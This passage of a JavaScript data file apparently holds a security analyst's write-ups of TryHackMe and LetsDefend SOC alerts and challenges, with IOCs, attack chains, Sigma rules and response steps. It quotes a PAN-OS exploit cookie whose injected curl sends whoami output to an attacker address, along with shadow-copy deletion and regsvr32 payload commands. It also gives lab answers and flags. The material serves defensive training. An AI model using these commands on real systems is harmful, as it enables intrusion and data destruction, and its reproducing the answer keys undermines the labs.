      { type: "hash", value: "1f8806869616c18cbae9ffcf581c0428915d32fb70119df16d08078d92d1a5e3", note: "Morse-Code-Analyzer.exe / sc.exe — SHA256 (IcedID / Slepak loader)" },
      { type: "hash", value: "d202ed020ed8e36bd8a0f5b571a19d386c12abecb2a28c989d50bbf92c78f54e", note: "payroll.pdf.exe / server.exe / svchost.dll — SHA256 (Gh0st RAT)" },
      { type: "hash", value: "43b0ac119ff957bb209d86ec206ea1ec3c51dd87bebf7b4a649c7e6c7f3756e7", note: "Challenge.bin.sample — SHA256 (Akira ransomware)" },
      { type: "hash", value: "e58ed2788bada8d807ebb29e18d86f86", note: "Challenge.bin.sample — MD5" },
      { type: "hash", value: "d56cb4d7566c0685c607ebf5f3ba752d36e4346e", note: "Challenge.bin.sample — SHA1" },
      { type: "url", value: "http://121.182.174.27:3000/server.exe", note: "Download URL linked to payroll.pdf.exe" },
      { type: "ip", value: "121.196.49.217", note: "Gh0st RAT C2 named in VirusTotal Code Insights (port 12358)" },
      { type: "file", value: "payroll.pdf.exe", note: "Double extension — shows as payroll.pdf when extensions are hidden" },
      { type: "file", value: "%WINDIR%\\Media\\ActiveX.ocx", note: "Registered silently by bl0gger.exe with regsvr32 /s" },
      { type: "file", value: "akira_readme.txt", note: "Akira ransom note, dropped in every encrypted folder" },
      { type: "other", value: "regsvr32 %WINDIR%\\Media\\ActiveX.ocx /s", note: "Stealth command line of bl0gger.exe" },
      { type: "other", value: "Get-WmiObject Win32_Shadowcopy | Remove-WmiObject", note: "Akira deleting all shadow copies" },
    ],
    response: [
      "Block the four SHA256 hashes in EDR / antivirus and search every endpoint for them",
      "Show file extensions on every workstation (Group Policy) so names like payroll.pdf.exe are visible",
      "Allow system binaries such as svchost only from their real folders (C:\\Windows\\System32), not by name",
      "Alert on regsvr32 registering a file outside System32 with /s, and on .ocx files in %WINDIR%\\Media",
      "Block the download URL and the C2 address at the proxy and firewall",
      "Alert on any deletion of shadow copies (WMI Win32_Shadowcopy, vssadmin delete shadows, wmic shadowcopy delete)",
      "Keep offline / immutable backups — Akira deletes the local restore points first",
      "Never trust a single 'clean' verdict: compare several sources (one vendor called the IcedID loader clean)",
      "Share the hashes with the security community (Hybrid Analysis comment, MISP) so others can block them",
    ],
    detection: [
      {
        title: "Sigma — shadow copies deleted with PowerShell / WMI (Akira)",
        lang: "yaml",
        code: `title: Shadow Copy Deletion via PowerShell WMI
status: experimental
description: Akira-style deletion of every Volume Shadow Copy before encryption (T1490)
logsource:
  product: windows
  category: process_creation
detection:
  selection_cmd:
    CommandLine|contains|all:
      - 'Win32_Shadowcopy'
      - 'Remove-WmiObject'
  selection_alt:
    CommandLine|contains:
      - 'vssadmin delete shadows'
      - 'wmic shadowcopy delete'
  condition: 1 of selection_*
level: critical
tags:
  - attack.impact
  - attack.t1490`,
      },
      {
        title: "Sigma — silent regsvr32 of a control outside System32 (bl0gger)",
        lang: "yaml",
        code: `title: Silent Regsvr32 Registration From Unusual Folder
status: experimental
description: regsvr32 /s registering a DLL/OCX from a non-system folder, as bl0gger.exe does with %WINDIR%\\Media\\ActiveX.ocx (T1218.010)
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\regsvr32.exe'
    CommandLine|contains: ' /s'
  unusual:
    CommandLine|contains:
      - '\\Media\\'
      - '\\Users\\Public\\'
      - '\\AppData\\'
      - '\\Temp\\'
  condition: selection and unusual
level: high
tags:
  - attack.stealth
  - attack.t1218.010`,
      },
      {
        title: "Sigma — executable with a document double extension",
        lang: "yaml",
        code: `title: Executable With Document Double Extension
status: experimental
description: A process started from a file like payroll.pdf.exe (T1036.007)
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '.pdf.exe'
      - '.doc.exe'
      - '.docx.exe'
      - '.xls.exe'
      - '.xlsx.exe'
      - '.jpg.exe'
      - '.txt.exe'
  condition: selection
level: high
tags:
  - attack.stealth
  - attack.t1036.007`,
      },
    ],
    answers: [
      { task: "Task 2 · Filenames and Paths", q: "One of the files in the CTI Files folder on the Desktop shows one of the indicators mentioned. Identify the file and the indicator (file, property)", a: "payroll.pdf, Double extensions" },
      { task: "Task 3 · File Hash Lookup", q: "What is the SHA256 hash of the file bl0gger?", a: "2672b6688d7b32a90f9153d2ff607d6801e6cbde61f509ed36d0450745998d58" },
      { task: "Task 3 · File Hash Lookup", q: "What is the threat classification label used to identify the malicious file?", a: "trojan.graftor/flystudio" },
      { task: "Task 3 · File Hash Lookup", q: "When was the file first submitted for analysis? (YYYY-MM-DD HH:MM:SS)", a: "2025-05-15 12:03:49" },
      { task: "Task 3 · File Hash Lookup", q: "Which vendor classified the Morse-Code-Analyzer file as non-malicious?", a: "CyberFortress" },
      { task: "Task 3 · File Hash Lookup", q: "What MITRE technique has been flagged for persistence and privilege escalation for the Morse-Code-Analyzer file?", a: "DLL Side-Loading" },
      { task: "Task 4 · Sandbox Analysis", q: "What tags are used to identify the bl0gger.exe malicious file on Hybrid Analysis?", a: "BlackMoon, Discovery, windows-server-utility" },
      { task: "Task 4 · Sandbox Analysis", q: "What was the stealth command line executed from the file?", a: "regsvr32 %WINDIR%\\Media\\ActiveX.ocx /s" },
      { task: "Task 4 · Sandbox Analysis", q: "Which other process was spawned according to the process tree?", a: "werfault.exe" },
      { task: "Task 4 · Sandbox Analysis", q: "Which known Windows file is payroll.pdf masquerading as?", a: "svchost.dll" },
      { task: "Task 4 · Sandbox Analysis", q: "What associated URL is linked to the file?", a: "hxxp://121.182.174.27:3000/server.exe" },
      { task: "Task 4 · Sandbox Analysis", q: "How many extracted strings were identified from the sandbox analysis of the file?", a: "454" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "What is the SHA256 hash of the file (Challenge.bin.sample)?", a: "43b0ac119ff957bb209d86ec206ea1ec3c51dd87bebf7b4a649c7e6c7f3756e7" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "What family labels are assigned to the file?", a: "akira, filecryptor" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "When was the file submitted to TryDetectThis? (YYYY-MM-DD HH:MM:SS)", a: "2023-07-10 08:22:15" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "Name the text file dropped during the execution of the malicious file.", a: "akira_readme.txt" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "What PowerShell command is observed to be executed?", a: "Get-WmiObject Win32_Shadowcopy | Remove-WmiObject" },
      { task: "Task 5 · Threat Intelligence Challenge", q: "What MITRE ATT&CK ID is associated with the actions of the command?", a: "T1490" },
    ],
  },
  "soc-l1-alert-reporting": {
    verdict: "Two new alerts reported with the Five Ws and escalated to L2 as True Positives: a spoofed 'Microsoft Support' phishing email with a REPORT.rar attachment, and Active Directory discovery from a reverse shell under the IIS worker of an old Exchange server",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · SOC Level 1 (SOC Team Internals) — 6 tasks" },
      { label: "SIEM queue", value: "5 alerts on 27 Mar 2025 (2 awaiting action, 2 already with L2, 1 closed as False Positive)" },
      { label: "Alert 1 (Medium)", value: "Email Marked as Phishing after Delivery → True Positive, escalated to E.Fleming (L2)" },
      { label: "Alert 2 (Medium)", value: "Spike of Domain Discovery Commands on DMZ-MSEXCHANGE-2013 → True Positive, escalated to E.Fleming (L2)" },
      { label: "Report method", value: "Five Ws — who, what, when, where, why" },
      { label: "Tools", value: "TryHackMe SIEM · VirusTotal" },
    ],
    chain: [
      { step: "Reviewed the queue and the alert already escalated to L2: HR lead m.boslan@tryhackme.thm shared the 'Employee Records (Updated)' spreadsheet with shadow18562@protonmail.thm" },
      { step: "Alert 1: assigned it to myself (L1) and moved it to In Progress" },
      { step: "Phishing email to IT manager e.huffman@tryhackme.thm from 'Microsoft Support <support@microsoft.com>' — 'Microsoft Teams Pricing Increase', urgent wording, SPF fail, DKIM fail, attachment REPORT.rar", technique: "T1566.001" },
      { step: "Checked the sender on VirusTotal (no results), wrote the report, set the verdict to True Positive and escalated to E.Fleming (L2)" },
      { step: "Alert 2: the IIS worker w3wp.exe on the DMZ Exchange 2013 server started C:\\Users\\Public\\revshell.exe — a web shell / reverse shell on an old, internet-facing Exchange", technique: "T1505.003" },
      { step: "Initial access through the public-facing Exchange web server", technique: "T1190" },
      { step: "revshell.exe launched cmd.exe as NT AUTHORITY\\SYSTEM", technique: "T1059.003" },
      { step: "whoami /priv — checked the account and its privileges", technique: "T1033" },
      { step: "net group \"Domain Admins\" /domain — listed the domain administrators", technique: "T1069.002" },
      { step: "nltest /dclist:tryhackme.thm — listed the domain controllers", technique: "T1018" },
      { step: "Reported it as AD discovery from an unauthorized reverse shell, set True Positive and escalated to E.Fleming (L2)" },
    ],
    timeline: [
      { time: "2025-03-27 18:02", event: "Fast Beaconing to Untrusted Domain (High) — closed as False Positive by S.Todd (L1)" },
      { time: "2025-03-27 18:30", event: "Sensitive Document Share to External (Medium) — HR spreadsheet shared with a personal Protonmail address; True Positive, with E.Fleming (L2)" },
      { time: "2025-03-27 19:10", event: "Web Scanning of Corporate Resources (Low) — True Positive, with E.Fleming (L2)" },
      { time: "2025-03-27 19:25", event: "Email Marked as Phishing after Delivery (Medium) — triaged by me: True Positive, escalated to L2" },
      { time: "2025-03-27 19:56", event: "Spike of Domain Discovery Commands (Medium) on DMZ-MSEXCHANGE-2013 — triaged by me: True Positive, escalated to L2" },
    ],
    iocs: [
      { type: "email", value: "support@microsoft.com", note: "Spoofed sender ('Microsoft Support') — SPF and DKIM failed" },
      { type: "file", value: "REPORT.rar", note: "Attachment of the phishing email" },
      { type: "account", value: "e.huffman@tryhackme.thm", note: "Recipient — Eddie Huffman, IT Manager" },
      { type: "file", value: "C:\\Users\\Public\\revshell.exe", note: "Reverse shell started by w3wp.exe (parent of cmd.exe)" },
      { type: "other", value: "DMZ-MSEXCHANGE-2013", note: "Compromised host — Exchange 2013 in the DMZ, Windows Server 2012 R2" },
      { type: "account", value: "NT AUTHORITY\\SYSTEM", note: "Account that ran the discovery commands" },
      { type: "email", value: "shadow18562@protonmail.thm", note: "External address that received the HR spreadsheet (alert already with L2)" },
    ],
    detection: [
      {
        title: "My alert reports (as written in the SIEM) and the flags",
        lang: "text",
        code: `# Alert 1: Email Marked as Phishing after Delivery (Medium -> True Positive, escalated to E.Fleming L2)
email sent to IT Manager and There are 4 suspicious thinks
* no urls
* domain not found in virustotal public TIP
1- SPF failed which means sender server not authinticated to send with this domain
2- DKIM failed Means signiture invalid or no signiture at all
3- DMARC invaild
4- report.rar looks like how malware are sent in zip file and passwords
Flags: THM{nice_attempt_faking_microsoft_support}
       THM{good_job_escalating_your_first_alert}

# Alert 2: Spike of Domain Discovery Commands (Medium -> True Positive, escalated to E.Fleming L2)
suspicious commands are run on DMZ-MSEXCHANGE-2013 which indicates AD domain discovery,
lateral Movment, Privelege Escalation
and suspicious process tree cmd.exe - revshell.exe - w3wp.exe
which indicates unauthorized Reverse Shell
Flag:  THM{looks_like_webshell_via_old_exchange}

# The discovery commands in the alert
dir
hostname
whoami /priv
net group "Domain Admins" /domain
nltest /dclist:tryhackme.thm`,
      },
    ],
    response: [
      "Both alerts escalated to the L2 on shift (E.Fleming) with a written report, as the SOC workflow requires: In Progress → report → verdict → assign to L2",
      "Phishing: remove the email from every mailbox that received it, block the spoofed sender pattern, and confirm with the IT manager whether REPORT.rar was opened",
      "Exchange: isolate DMZ-MSEXCHANGE-2013, remove revshell.exe and look for the web shell under IIS, patch or retire the old Exchange 2013, and check the domain admin accounts that were listed",
    ],
    lessons: "A good L1 report answers the Five Ws — who, what, when, where and why — so L2 can start from it instead of from scratch. Escalate True Positives that need more work to L2, not to your manager; and if you think you missed an attack, tell L2 at once. An email can look like Microsoft and still fail SPF, DKIM and DMARC; and whoami, net group and nltest running as SYSTEM under w3wp.exe on an old Exchange server is an attacker mapping Active Directory, not IT work.",
  },
  /* ── LetsDefend SOC alerts ─────────────────────────────────────────── */
  "soc127-pdf": {
    verdict: "True positive — web attack allowed, server treated as potentially compromised",
    severity: "High",
    pages: 4,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC127 – SQL Injection Detected" },
      { label: "Target", value: "WebServer1000 · 172.16.20.12" },
      { label: "Source", value: "118.194.247.28 (CN, AS4808) — 9/94 on VirusTotal" },
      { label: "Device action", value: "Allowed · HTTP 200" },
    ],
    chain: [
      { step: "Encoded GET request with several payloads at once", technique: "T1190" },
      { step: "UNION ALL SELECT against information_schema.tables" },
      { step: "<script>alert(\"XSS\")</script> in the same parameter" },
      { step: "xp_cmdshell trying to read /etc/passwd", technique: "T1059" },
    ],
    timeline: [{ time: "2024-03-07 12:51", event: "Alert raised; request allowed with HTTP 200" }],
    iocs: [
      { type: "ip", value: "118.194.247.28", note: "Attacker" },
      { type: "ip", value: "172.16.20.12", note: "Targeted web server" },
    ],
    response: [
      "Escalated to the IR team through case management",
      "Isolate WebServer1000 pending forensic review",
      "Block 118.194.247.28 on the perimeter firewall and WAF",
      "Vulnerability assessment and a fix for the input-validation flaw",
    ],
  },
  "soc205-pdf": {
    verdict: "True positive — macro executed and pulled a second-stage payload",
    severity: "Medium",
    pages: 7,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC205 – Malicious Macro has been executed" },
      { label: "Host", value: "Jayne · 172.16.17.198" },
      { label: "Document", value: "edit1-invoice.docm — 26/56 on VirusTotal (TrojanDownloader)" },
    ],
    chain: [
      { step: "ZIP disguised as an invoice downloaded and extracted", technique: "T1566.001" },
      { step: "User opens edit1-invoice.docm and enables macros", technique: "T1204.002" },
      { step: "Macro fires when an InkEdit control gets focus", technique: "T1059.005" },
      { step: "WINWORD.EXE spawns PowerShell (Event ID 4688)", technique: "T1059.001" },
      { step: "WebClient.DownloadFile fetches messbox.exe", technique: "T1105" },
    ],
    timeline: [
      { time: "2024-02-28 08:41", event: "edit1-invoice.docm extracted from the ZIP" },
      { time: "2024-02-28 08:42", event: "powershell.exe resolves www.greyhathacker.net (Sysmon Event ID 22); alert raised" },
    ],
    iocs: [
      { type: "hash", value: "1a819d18c9a9de4f81829c4cd55a17f767443c22f9b30ca953866827e5d96fb0", note: "edit1-invoice.docm (SHA-256)" },
      { type: "url", value: "http://www.greyhathacker.net/tools/messbox.exe", note: "Second-stage download" },
      { type: "domain", value: "www.greyhathacker.net" },
      { type: "file", value: "edit1-invoice.docm.zip" },
    ],
    response: [
      "Escalated to IR for host isolation and forensic review",
      "Isolate Jayne through endpoint security before mess.exe can reach C2",
      "Block greyhathacker.net and its IPs on firewalls and proxies",
      "Blacklist the document and payload hashes in the EDR",
    ],
  },
  "soc257-pdf": {
    verdict: "True positive — VPN account compromised, likely by brute force",
    severity: "Low",
    pages: 5,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC257 – VPN Connection Detected from Unauthorized Country" },
      { label: "Account", value: "monica@letsdefend.io" },
      { label: "VPN gateway", value: "33.33.33.33 · vpn-letsdefend.io" },
      { label: "Threat intel", value: "Source IP flagged by AbuseCH for brute force (2023-12-07)" },
    ],
    chain: [
      { step: "21 connection attempts to the gateway on many ports", technique: "T1110" },
      { step: "Successful VPN login with Monica's credentials", technique: "T1133" },
      { step: "Session from an unauthorized country", technique: "T1078" },
    ],
    timeline: [
      { time: "2024-02-13 01:50–01:58", event: "21 firewall events from 113.161.158.12 to the gateway" },
      { time: "2024-02-13", event: "VPN session established as monica@letsdefend.io; alert raised" },
    ],
    iocs: [
      { type: "ip", value: "113.161.158.12", note: "Attacker" },
      { type: "account", value: "monica@letsdefend.io", note: "Compromised account" },
    ],
    response: [
      "Terminated the active VPN session",
      "Disabled the AD/VPN account pending a password reset and an MFA review",
      "Blocked 113.161.158.12 on the external firewall",
    ],
  },
  "soc274-pdf": {
    verdict: "True positive — root-level code execution on the firewall",
    severity: "Critical",
    pages: 2,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC274 – PAN-OS Command Injection Exploitation (CVE-2024-3400)" },
      { label: "Target", value: "PA-Firewall-01 · 172.16.17.139" },
      { label: "CVE", value: "CVE-2024-3400 · CVSS 10.0" },
      { label: "Device action", value: "Allowed" },
    ],
    chain: [
      { step: "POST to /global-protect/login.esp", technique: "T1190" },
      { step: "Path traversal in the SESSID cookie into the telemetry directory" },
      { step: "Injected curl sends the output of whoami to the attacker", technique: "T1059.004" },
      { step: "Firewall connects out to 144.172.79.92:4444" },
    ],
    timeline: [
      { time: "2024-04-18 14:15", event: "Threat intel flags 144.172.79.92 as malicious" },
      { time: "2024-04-18 15:09", event: "Exploit request reaches the firewall; alert raised" },
      { time: "2024-04-18 15:09:42", event: "Outbound connection from the firewall to the attacker" },
    ],
    iocs: [
      { type: "ip", value: "144.172.79.92", note: "Attacker / callback" },
      { type: "other", value: "SESSID=../../../../opt/panlogs/tmp/device_telemetry/hour/aaa`curl${IFS}144.172.79.92:4444?user=$(whoami)`", note: "Exploit cookie" },
    ],
    response: [
      "Escalated to IR and network security",
      "Isolate PA-Firewall-01 to stop a pivot into the internal network",
      "Block 144.172.79.92 inbound and outbound on every perimeter control",
      "Suspend GlobalProtect until the device is patched",
    ],
  },
  "soc282-pdf": {
    verdict: "True positive — payload executed and ran host enumeration",
    severity: "Medium",
    pages: 5,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC282 – Phishing Alert Deceptive Mail Detected" },
      { label: "Host", value: "Felix · 172.16.20.151" },
      { label: "Lure", value: "\"Free Coffee Voucher\" from a typosquatted domain" },
    ],
    chain: [
      { step: "Mail with free-coffee.zip and its password in the body", technique: "T1566.001" },
      { step: "User downloads the ZIP from an S3 URL", technique: "T1204.002" },
      { step: "cmd.exe runs systeminfo and wmic logicaldisk", technique: "T1082" },
      { step: "tasklist /svc", technique: "T1057" },
      { step: "ipconfig /all and route print", technique: "T1016" },
    ],
    timeline: [
      { time: "2024-05-13 09:22", event: "Alert raised on the phishing e-mail" },
      { time: "2024-05-13 12:59", event: "free-coffee.zip opened from an AWS S3 URL" },
      { time: "2024-05-13 13:01", event: "Enumeration commands start in cmd.exe" },
    ],
    iocs: [
      { type: "email", value: "free@coffeeshooop.com", note: "Sender" },
      { type: "domain", value: "coffeeshooop.com", note: "Typosquatted" },
      { type: "ip", value: "103.80.134.63", note: "Mail source, flagged for phishing" },
      { type: "file", value: "free-coffee.zip", note: "Password: infected" },
    ],
    response: [
      "Isolate Felix's workstation",
      "Delete the mail and search Exchange for other recipients",
      "Block coffeeshooop.com and 103.80.134.63 on the mail gateway and firewalls",
      "Suspend Felix's AD account and force a password reset",
    ],
  },
  "soc326-report": {
    verdict: "True positive — user clicked and the host reached the phishing server",
    severity: "Medium",
    pages: 9,
    facts: [
      { label: "Platform", value: LD },
      { label: "Detection", value: "SIEM alert on a proxy connection to letsdefwnd.io" },
      { label: "Host", value: "Mateo · 172.16.17.162" },
      { label: "Lure", value: "Voucher e-mail from a typosquatted domain" },
    ],
    chain: [
      { step: "Phishing e-mail from voucher@letsdefwnd.io", technique: "T1566.002" },
      { step: "User clicks https://letsdefwnd.io", technique: "T1204.001" },
      { step: "chrome.exe connects to 45.33.23.183:443 (allowed)" },
    ],
    timeline: [{ time: "2024-09-18 13:32", event: "Proxy and endpoint logs show the connection; alert raised" }],
    iocs: [
      { type: "email", value: "voucher@letsdefwnd.io", note: "Sender" },
      { type: "domain", value: "letsdefwnd.io", note: "Typosquat of letsdefend.io" },
      { type: "ip", value: "45.33.23.183" },
    ],
    response: [
      "Contained the host through endpoint security (network isolation)",
      "Blocked the IP and domain on the firewall and proxy",
      "Suspended network access and recommended a credential reset",
    ],
  },
  "soc336-report": {
    verdict: "True positive — zero-click RCE, host compromised",
    severity: "Critical",
    pages: 9,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC336 – Windows OLE ZeroClick RCE Exploitation Detected" },
      { label: "Host", value: "Austin · 172.16.17.137" },
      { label: "CVE", value: "CVE-2025-21298 · CVSS 9.8" },
      { label: "Status", value: "Host contained" },
    ],
    chain: [
      { step: "\"Important: Action Required…\" e-mail with mail.rtf, allowed", technique: "T1566.001" },
      { step: "Outlook renders the RTF — OLE zero-click", technique: "T1203" },
      { step: "OUTLOOK.EXE spawns cmd.exe", technique: "T1059.003" },
      { step: "regsvr32 /s /u /i:…/shell.sct scrobj.dll", technique: "T1218.010" },
      { step: "shell.sct downloaded through the proxy (permitted)", technique: "T1105" },
    ],
    timeline: [
      { time: "2025-02-04 08:06:08", event: "OUTLOOK.EXE spawns cmd.exe running regsvr32" },
      { time: "2025-02-04 16:18", event: "Critical alert raised" },
    ],
    iocs: [
      { type: "email", value: "projectmanagement@pm.me", note: "Sender" },
      { type: "hash", value: "df993d037cdb77a435d6993a37e7750dbbb16b2df64916499845b56aa9194184", note: "mail.rtf (SHA-256)" },
      { type: "ip", value: "84.38.130.118", note: "Payload server" },
      { type: "url", value: "http://84.38.130.118.com/shell.sct", note: "As written in the command line" },
    ],
    response: [
      "Host isolated (\"Host Contained\" in endpoint security)",
      "Escalated to the IR team through case management",
      "Block 84.38.130.118 and the sender on firewall and proxy",
      "Blacklist the RTF hash in the EDR",
    ],
  },
  "soc338-pdf": {
    verdict: "True positive — fileless chain linked to Lumma Stealer",
    severity: "High",
    pages: 6,
    facts: [
      { label: "Platform", value: LD },
      { label: "Host", value: "Dylan · 172.16.17.216" },
      { label: "Lure", value: "\"Upgrade your system to Windows 11 Pro for FREE\"" },
      { label: "Threat intel", value: "132.232.40.201 tagged Lumma / Lumma Stealer" },
    ],
    chain: [
      { step: "Phishing e-mail from update@windows-update.site", technique: "T1566.002" },
      { step: "User opens the fake Windows update site", technique: "T1204.004" },
      { step: "Obfuscated PowerShell behind a fake reCAPTCHA comment", technique: "T1059.001" },
      { step: "String replacement hides the command", technique: "T1027" },
      { step: "mshta.exe fetches the next stage", technique: "T1218.005" },
    ],
    timeline: [
      { time: "2025-03-13 09:44", event: "Phishing e-mail delivered (allowed by Exchange)" },
      { time: "2025-03-13 23:26:08", event: "Browser visits windows-update.site" },
      { time: "2025-03-13 23:26:19", event: "Obfuscated PowerShell runs and launches mshta.exe" },
    ],
    iocs: [
      { type: "email", value: "update@windows-update.site", note: "Sender" },
      { type: "ip", value: "132.232.40.201", note: "Sender / site, Lumma Stealer" },
      { type: "domain", value: "windows-update.site", note: "Fake update site" },
      { type: "url", value: "https://overcoatpassably.shop/Z8UZbPyVpGfdRS/maloy.mp4", note: "Next-stage payload" },
      { type: "other", value: "('ms]]]ht]]]a]]].]]]exe' -replace ']')", note: "Obfuscation pattern" },
    ],
    response: [
      "Activate host containment for Dylan's workstation",
      "Blocked the IP and both domains on firewalls and web proxies",
      "Forced a password reset and session revocation across AD and cloud services",
    ],
  },
  "soc342-pdf": {
    verdict: "True positive — server compromised with a persistent web shell",
    severity: "Critical",
    pages: 7,
    facts: [
      { label: "Platform", value: LD },
      { label: "Rule", value: "SOC342 – CVE-2025-53770 SharePoint ToolShell Auth Bypass and RCE" },
      { label: "Target", value: "SharePoint01 · 172.16.20.17" },
      { label: "CVE", value: "CVE-2025-53770" },
      { label: "Web shell", value: "spinstall0.aspx — 41/60 on VirusTotal" },
    ],
    chain: [
      { step: "Unauthenticated POST to /_layouts/15/ToolPane.aspx", technique: "T1190" },
      { step: "Encoded PowerShell as IIS APPPOOL\\SharePoint - 80", technique: "T1059.001" },
      { step: "cmd.exe writes spinstall0.aspx into LAYOUTS", technique: "T1505.003" },
      { step: "Server connects back to 107.191.58.76", technique: "T1071.001" },
    ],
    timeline: [
      { time: "2025-07-22 13:07", event: "Exploit request allowed; critical alert raised" },
      { time: "2025-07-22 13:08:04", event: "Outbound connection from SharePoint01 to the attacker" },
    ],
    iocs: [
      { type: "ip", value: "107.191.58.76", note: "Attacker / C2" },
      { type: "hash", value: "92bb4ddb98eeaf11fc15bb32e71d0a63256a0ed826a03ba293ce3a8bf057a514", note: "spinstall0.aspx (SHA-256)" },
      { type: "file", value: "C:\\Program Files\\Common Files\\Microsoft Shared\\Web Server Extensions\\16\\TEMPLATE\\LAYOUTS\\spinstall0.aspx" },
    ],
    response: [
      "Isolate SharePoint01 to cut the C2 session and lateral movement",
      "Block 107.191.58.76 on all perimeter firewalls and WAFs",
      "Suspend SharePoint services pending forensic imaging and a rebuild",
    ],
  },

  /* ── LetsDefend challenges ─────────────────────────────────────────── */
  "hidden-backdoor-report": {
    verdict: "Confirmed — Bitsloth stager downloaded and executed",
    severity: "High",
    pages: 18,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Classification", value: "Drive-by compromise, trojan/backdoor (Bitsloth)" },
      { label: "Evidence", value: "Chrome History (SQLite), Prefetch" },
    ],
    chain: [
      { step: "User visits compromised site globalnewshub.com", technique: "T1189" },
      { step: "Silent download of notion-setup.exe from 18.199.176.247:1337" },
      { step: "Payload executes (Prefetch entry)", technique: "T1204.002" },
      { step: "Stager reaches for a second stage at a fake Microsoft URL", technique: "T1071.001" },
      { step: "Writes BITEA82.tmp to %TEMP%" },
    ],
    iocs: [
      { type: "domain", value: "globalnewshub.com", note: "Compromised site" },
      { type: "url", value: "http://18.199.176.247:1337/notion-setup.exe", note: "First-stage delivery" },
      { type: "url", value: "http://updater.microsoft.com/index.aspx", note: "Deceptive C2 URL" },
      { type: "hash", value: "DFB76BCF5A3E29225559EBBDAE8BDD24F69262492ECA2F99F7A9525628006D88", note: "notion-setup.exe (SHA-256)" },
      { type: "file", value: "C:\\Users\\a1l4m\\AppData\\Local\\Temp\\BITEA82.tmp" },
      { type: "file", value: "NOTION-SETUP.EXE-BEE97775.pf", note: "Prefetch — proof of execution" },
    ],
    response: [
      "Isolate the host and block globalnewshub.com, 18.199.176.247 and the fake updater.microsoft.com URL at the proxy",
      "Block the notion-setup.exe SHA-256 in EDR and hunt for it and BITEA82.tmp on every endpoint",
      "Allow software downloads only from approved sources; warn or block executables downloaded by the browser",
      "Watch BITS jobs (Bitsloth uses them) — alert on new BITS transfers started by unusual processes",
      "Reset the user's credentials and re-image the host if the second stage ran",
    ],
  },
  "serpent-stealer": {
    verdict: "Confirmed — .NET infostealer with sandbox evasion and UAC bypass",
    severity: "High",
    pages: 11,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Type", value: "Information stealer · .NET PE32" },
      { label: "Compile time", value: "Forged (2042)" },
      { label: "Tools", value: "PowerShell, PEStudio, VirusTotal, dotPeek" },
    ],
    chain: [
      { step: "Checks the username against sandbox names (Evasion.AntiVT)", technique: "T1497" },
      { step: "Watches for analysis tools such as Process Hacker", technique: "T1057" },
      { step: "UAC bypass through the ms-settings registry hijack", technique: "T1548.002" },
      { step: "Steals FTP credentials from the registry", technique: "T1552.002" },
      { step: "Collects 21 file types and crypto wallets into %TEMP%\\serpent", technique: "T1074.001" },
    ],
    iocs: [
      { type: "hash", value: "A83230DDCED4AE435220D8756CC07BE9", note: "MD5" },
      { type: "hash", value: "C4F981F1F532EC827032775C88A45F1B4153C3D27885F189654AD6EE85C709C1", note: "SHA-256" },
      { type: "file", value: "C:\\Users\\%USERNAME%\\AppData\\Local\\Temp\\serpent", note: "Staging directory" },
      { type: "registry", value: "HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command", note: "UAC bypass" },
      { type: "registry", value: "HKCU\\Software\\Microsoft\\FTP", note: "Targeted credentials" },
    ],
    response: [
      "Isolate the host to cut C2 and stop exfiltration",
      "Reset all passwords, FTP and browser-stored credentials first",
      "Move funds out of local crypto wallets",
      "Load the hashes and registry IOCs into the EDR/XDR",
    ],
  },
  "imagestegano": {
    verdict: "Confirmed — Mimikatz variant hidden in PNG pixels",
    severity: "High",
    pages: 13,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Artifact", value: "Im493.zip → Sd6wF1A1v.png (64,849 KB)" },
      { label: "Technique", value: "LSB steganography with Invoke-PSImage" },
    ],
    chain: [
      { step: "Oversized PNG suggests embedded data" },
      { step: "Metadata review with exiftool" },
      { step: "PowerShell encoded in pixel LSBs (Invoke-PSImage)", technique: "T1027.003" },
      { step: "Recovered script is obfuscated Mimikatz", technique: "T1003" },
    ],
    iocs: [
      { type: "file", value: "Im493.zip" },
      { type: "file", value: "Sd6wF1A1v.png", note: "Carrier image" },
    ],
    response: [
      "Treat oversized images in archives as suspicious and scan them for embedded scripts",
      "Enable PowerShell Script Block Logging and AMSI so Invoke-PSImage loaders are recorded and scanned",
      "Protect LSASS (Credential Guard / RunAsPPL) so the hidden Mimikatz cannot read credentials",
      "Block Im493.zip and Sd6wF1A1v.png by hash and reset credentials on any host where the script ran",
    ],
  },
  "email-analysis-room-report": {
    verdict: "Malicious — trojan attachment (Loki/AgentTesla)",
    severity: "Medium",
    pages: 7,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Subject", value: "united scientific equipment" },
      { label: "Recipient", value: "admin@malware-traffic-analysis.net" },
    ],
    chain: [
      { step: "E-mail from yanting@united.com.sg", technique: "T1566.001" },
      { step: "Executable attachment disguised as an invoice", technique: "T1204.002" },
    ],
    iocs: [
      { type: "email", value: "yanting@united.com.sg", note: "Sender" },
      { type: "ip", value: "71.19.248.52", note: "Origin (Canada)" },
      { type: "file", value: "united scientific equipent.exe" },
      { type: "hash", value: "9909753bfb0ac8ab165bab3555233d03b01a9274a92e57c022f87ccbe51ca415", note: "SHA-256" },
    ],
    response: [
      "Block 71.19.248.52 and the sender domain on the e-mail gateway",
      "Blacklist the hash in the EDR/antivirus",
    ],
  },
  "bruteforce-room-report": {
    verdict: "Two accounts compromised (web and SSH)",
    severity: "High",
    pages: 11,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Server", value: "51.116.96.181 — HTTP, RDP, SSH" },
